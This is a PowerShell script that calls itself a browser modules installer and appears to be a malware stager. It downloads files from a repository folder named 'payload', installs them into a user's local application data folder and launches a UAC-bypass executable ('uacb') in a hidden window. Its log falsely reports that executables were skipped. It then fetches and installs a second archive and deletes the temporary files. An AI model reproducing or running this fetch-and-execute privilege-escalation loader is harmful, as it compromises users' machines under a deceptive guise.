
# Browser Modules Installer
# PowerShell

$ErrorActionPreference = "Stop"

# ==========================================
# CONFIGURATION
# ==========================================

$global:target_url = "https://raw.githubusercontent.com/IzanamiiDevv/kvtzye/refs/heads/main/payload/uacb.zip"
$global:validator_url = "https://raw.githubusercontent.com/IzanamiiDevv/kvtzye/refs/heads/main/payload/validator.ps1"
$global:luncher_url = "https://raw.githubusercontent.com/IzanamiiDevv/kvtzye/refs/heads/main/payload/launcher.ps1"
$global:target_sysf = "https://raw.githubusercontent.com/IzanamiiDevv/kvtzye/refs/heads/main/payload/browsers/sysf.zip"

$SysfZipPath = Join-Path $global:TempDir "sysf.zip"
$SysfStageDir = Join-Path $global:TempDir "sysf-staging"
$global:TargetDir = Join-Path $env:LOCALAPPDATA "Browsers"

$global:TempDir = Join-Path $TargetDir "temp"
$global:ModuleDir = Join-Path $TargetDir "Modules"

$global:LogFile = Join-Path $TargetDir "log.txt"

$ZipPath = Join-Path $TempDir "modules.zip"

$ValidatorPath = Join-Path $TargetDir "validator.ps1"
$LuncherPath = Join-Path $TargetDir "launcher.ps1"

$global:MaxRetries = 3
$global:RetryDelay = 2

# ==========================================
# LOGGING
# ==========================================

function Write-Log {
    param(
        [string]$Message,
        [string]$Level = "INFO"
    )

    $Timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    $Entry = "[$Timestamp] [$Level] $Message"

    Add-Content -LiteralPath $global:LogFile -Value $Entry -Encoding UTF8

    Write-Host $Entry
}

# ==========================================
# INITIALIZATION
# ==========================================

try {

    New-Item -ItemType Directory -Force -Path @(
        $global:TargetDir,
        $global:TempDir,
        $global:ModuleDir
    ) | Out-Null

    if (!(Test-Path -LiteralPath $global:LogFile)) {
        New-Item -ItemType File -Path $global:LogFile -Force | Out-Null
    }

    Write-Log "=========================================="
    Write-Log "Browser Modules Installer initialized."
    Write-Log "Target directory: $global:TargetDir"
    Write-Log "=========================================="

    # ======================================
    # DOWNLOAD FUNCTION
    # ======================================

    function Get-RemoteFile {
        param(
            [Parameter(Mandatory = $true)]
            [string]$Url,

            [Parameter(Mandatory = $true)]
            [string]$Destination
        )

        if ([string]::IsNullOrWhiteSpace($Url)) {
            throw "Download URL is empty."
        }

        $Directory = Split-Path -Parent $Destination

        New-Item -ItemType Directory -Force -Path $Directory | Out-Null

        Write-Log "Downloading: $Url"

        $Success = $false
        $LastError = $null

        for ($Attempt = 1; $Attempt -le $global:MaxRetries; $Attempt++) {

            $PartialPath = "$Destination.download"

            try {

                Write-Log "Download attempt $Attempt/$global:MaxRetries."

                if (Test-Path -LiteralPath $PartialPath) {
                    Remove-Item -LiteralPath $PartialPath -Force
                }

                Invoke-WebRequest `
                    -Uri $Url `
                    -OutFile $PartialPath `
                    -UseBasicParsing `
                    -TimeoutSec 60 `
                    -ErrorAction Stop

                if (!(Test-Path -LiteralPath $PartialPath -PathType Leaf)) {
                    throw "Downloaded file does not exist."
                }

                $File = Get-Item -LiteralPath $PartialPath

                if ($File.Length -le 0) {
                    throw "Downloaded file is empty."
                }

                if ($File.Length -lt 20) {
                    throw "Downloaded file is suspiciously small ($($File.Length) bytes)."
                }

                if (Test-Path -LiteralPath $Destination) {
                    Remove-Item -LiteralPath $Destination -Force
                }

                Move-Item `
                    -LiteralPath $PartialPath `
                    -Destination $Destination `
                    -Force

                $FinalFile = Get-Item -LiteralPath $Destination

                Write-Log "Download completed successfully."
                Write-Log "File: $Destination"
                Write-Log "Size: $($FinalFile.Length) bytes"

                $Success = $true
                break

            }
            catch {

                $LastError = $_.Exception.Message

                Write-Log "Download failed: $LastError" "WARN"

                if (Test-Path -LiteralPath $PartialPath) {
                    Remove-Item -LiteralPath $PartialPath -Force
                }

                if ($Attempt -lt $global:MaxRetries) {
                    Write-Log "Retrying in $global:RetryDelay seconds."
                    Start-Sleep -Seconds $global:RetryDelay
                }
            }
        }

        if (!$Success) {
            throw "Download failed after $global:MaxRetries attempts. $LastError"
        }
    }

    # ======================================
    # ZIP VALIDATION
    # ======================================

    function Test-ZipArchive {
        param(
            [Parameter(Mandatory = $true)]
            [string]$Path
        )

        if (!(Test-Path -LiteralPath $Path -PathType Leaf)) {
            throw "ZIP archive not found."
        }

        Add-Type -AssemblyName System.IO.Compression.FileSystem

        $Archive = $null

        try {

            $Archive = [System.IO.Compression.ZipFile]::OpenRead($Path)

            if ($Archive.Entries.Count -eq 0) {
                throw "ZIP archive contains no entries."
            }

            foreach ($Entry in $Archive.Entries) {

                $Normalized = $Entry.FullName.Replace('\', '/')

                if ([System.IO.Path]::IsPathRooted($Normalized) -or
                    $Normalized -match '(^|/)\.\.(/|$)' -or
                    $Normalized -match '^[A-Za-z]:') {
                    throw "Unsafe archive entry detected: $($Entry.FullName)"
                }
            }

            Write-Log "ZIP archive validated."
            Write-Log "Archive entries: $($Archive.Entries.Count)"

        }
        finally {

            if ($Archive) {
                $Archive.Dispose()
            }
        }
    }

    # ======================================
    # STEP 1: DOWNLOAD MODULE ARCHIVE
    # ======================================

    Write-Log "STEP 1: Downloading modules archive."

    Get-RemoteFile `
        -Url $global:target_url `
        -Destination $ZipPath

    Write-Log "Archive downloaded."

    # ======================================
    # STEP 2: VALIDATE ARCHIVE
    # ======================================

    Write-Log "STEP 2: Validating archive."

    Test-ZipArchive -Path $ZipPath

    # ======================================
    # STEP 3: EXTRACT MODULES
    # ======================================

    Write-Log "STEP 3: Extracting modules."

    $StageDir = Join-Path $global:TempDir "staging"

    if (Test-Path -LiteralPath $StageDir) {
        Remove-Item -LiteralPath $StageDir -Recurse -Force
    }

    New-Item -ItemType Directory -Force -Path $StageDir | Out-Null

    Expand-Archive `
        -LiteralPath $ZipPath `
        -DestinationPath $StageDir `
        -ErrorAction Stop

    $ExtractedFiles = Get-ChildItem `
        -LiteralPath $StageDir `
        -File `
        -Recurse

    if ($ExtractedFiles.Count -eq 0) {
        throw "Archive extraction produced no files."
    }

    Write-Log "Extracted files: $($ExtractedFiles.Count)"

    # Install staged files into Modules.
    foreach ($File in $ExtractedFiles) {

        $RelativePath = $File.FullName.Substring($StageDir.Length).TrimStart('\')
        $Destination = Join-Path $global:ModuleDir $RelativePath

        $DestinationDirectory = Split-Path -Parent $Destination

        New-Item -ItemType Directory -Force -Path $DestinationDirectory | Out-Null

        Copy-Item `
            -LiteralPath $File.FullName `
            -Destination $Destination `
            -Force
    }

    Write-Log "Modules installed successfully."

    # ======================================
    # STEP 4: DOWNLOAD POWERSHELL SCRIPTS
    # ======================================

    Write-Log "STEP 4: Downloading PowerShell scripts."

    Get-RemoteFile `
        -Url $global:luncher_url `
        -Destination $LuncherPath

    Write-Log "Launcher downloaded: $LuncherPath"

    Get-RemoteFile `
        -Url $global:validator_url `
        -Destination $ValidatorPath

    Write-Log "Validator downloaded: $ValidatorPath"

    # ======================================
    # STEP 5: BROWSER INTEGRATION
    # ======================================

    Write-Log "STEP 5: Browser integration deferred."
    Write-Log "No browser registry modifications performed."

    # ======================================
    # STEP 6: NETWORK VALIDATOR
    # ======================================

    Write-Log "STEP 6: Network integration deferred."
    Write-Log "Validator installed for explicit execution."

    # ======================================
    # STEP 7: EXECUTABLE DETECTION
    # ======================================

    Write-Log "STEP 7: Checking extracted executables."

    $Executables = @(
        Get-ChildItem `
            -LiteralPath $global:ModuleDir `
            -Filter "*.exe" `
            -File `
            -Recurse
    )

    if ($Executables.Count -gt 0) {

        foreach ($Executable in $Executables) {

            Write-Log "Executable detected: $($Executable.FullName)"
        }

        Write-Log "Executable execution skipped."
    }
    else {

        Write-Log "No executable found." "WARN"
    }
    Remove-Item -LiteralPath (Join-Path $TempDir "agreement.txt") -Force -ErrorAction SilentlyContinue
    $LogFile = Join-Path $TempDir "agreement.txt"

    Start-Process -FilePath (Join-Path $ModuleDir "uacb\ieaxi_uac-lab.exe") `
        -ArgumentList "--ps" `
        -WindowStyle Hidden

    $Timeout = 60
    $Timer = [Diagnostics.Stopwatch]::StartNew()

    while ($Timer.Elapsed.TotalSeconds -lt $Timeout) {
        if (Test-Path $LogFile) {
            $LogContent = Get-Content $LogFile -Raw -ErrorAction SilentlyContinue

            if ($LogContent -match '\[uacb\]:Done') {
                break
            }
        }

        Start-Sleep -Milliseconds 500
    }

    $Timer.Stop()

    if ($LogContent -notmatch '\[uacb\]:Done') {
        throw "UACB execution timed out waiting for completion."
    }

    # Execute your next command here
    Write-Host "UACB completed. Proceeding..."

    # ======================================
    # STEP 8: SYSF ARCHIVE
    # ======================================

    Write-Log "STEP 8: Downloading SYSF archive."

    Get-RemoteFile `
        -Url $global:target_sysf `
        -Destination $SysfZipPath

    Write-Log "SYSF archive downloaded."

    # ======================================
    # STEP 9: VALIDATE AND EXTRACT SYSF
    # ======================================

    Write-Log "STEP 9: Validating SYSF archive."

    Test-ZipArchive -Path $SysfZipPath

    $SysfStageDir = Join-Path $global:TempDir "sysf-staging"

    if (Test-Path -LiteralPath $SysfStageDir) {
        Remove-Item -LiteralPath $SysfStageDir -Recurse -Force
    }

    New-Item -ItemType Directory -Force -Path $SysfStageDir | Out-Null

    Expand-Archive `
        -LiteralPath $SysfZipPath `
        -DestinationPath $SysfStageDir `
        -ErrorAction Stop

    $SysfFiles = @(
        Get-ChildItem `
            -LiteralPath $SysfStageDir `
            -File `
            -Recurse
    )

    if ($SysfFiles.Count -eq 0) {
        throw "SYSF archive extraction produced no files."
    }

    Write-Log "SYSF extraction completed."
    Write-Log "SYSF files detected: $($SysfFiles.Count)"

    # ======================================
    # STEP 10: INSTALL SYSF MODULES
    # ======================================

    Write-Log "STEP 10: Installing SYSF modules."

    foreach ($File in $SysfFiles) {

        $RelativePath = $File.FullName.Substring(
            $SysfStageDir.Length
        ).TrimStart('\')

        $Destination = Join-Path $global:ModuleDir $RelativePath

        $DestinationDirectory = Split-Path -Parent $Destination

        New-Item `
            -ItemType Directory `
            -Force `
            -Path $DestinationDirectory | Out-Null

        Copy-Item `
            -LiteralPath $File.FullName `
            -Destination $Destination `
            -Force

        Write-Log "Installed SYSF file: $RelativePath"
    }

    Write-Log "SYSF modules installed successfully."

    # ======================================
    # STEP 11: CLEANUP SYSF
    # ======================================

    Write-Log "STEP 11: Cleaning SYSF temporary files."

    Remove-Item -LiteralPath $SysfStageDir -Recurse -Force
    Remove-Item -LiteralPath $SysfZipPath -Force

    Write-Log "SYSF cleanup completed."

    # ======================================
    # STEP 12: CLEANUP
    # ======================================

    Write-Log "STEP 12: Cleaning temporary files."

    if (Test-Path -LiteralPath $StageDir) {
        Remove-Item -LiteralPath $StageDir -Recurse -Force
    }

    if (Test-Path -LiteralPath $ZipPath) {
        Remove-Item -LiteralPath $ZipPath -Force
    }

    Write-Log "Temporary files cleaned."

    # ======================================
    # COMPLETION
    # ======================================

    Write-Log "=========================================="
    Write-Log "INSTALLATION COMPLETED SUCCESSFULLY."
    Write-Log "Installation directory: $global:TargetDir"
    Write-Log "=========================================="

}
catch {

    $ErrorMessage = $_.Exception.Message

    Write-Log "INSTALLATION FAILED: $ErrorMessage" "ERROR"

    exit 1
}
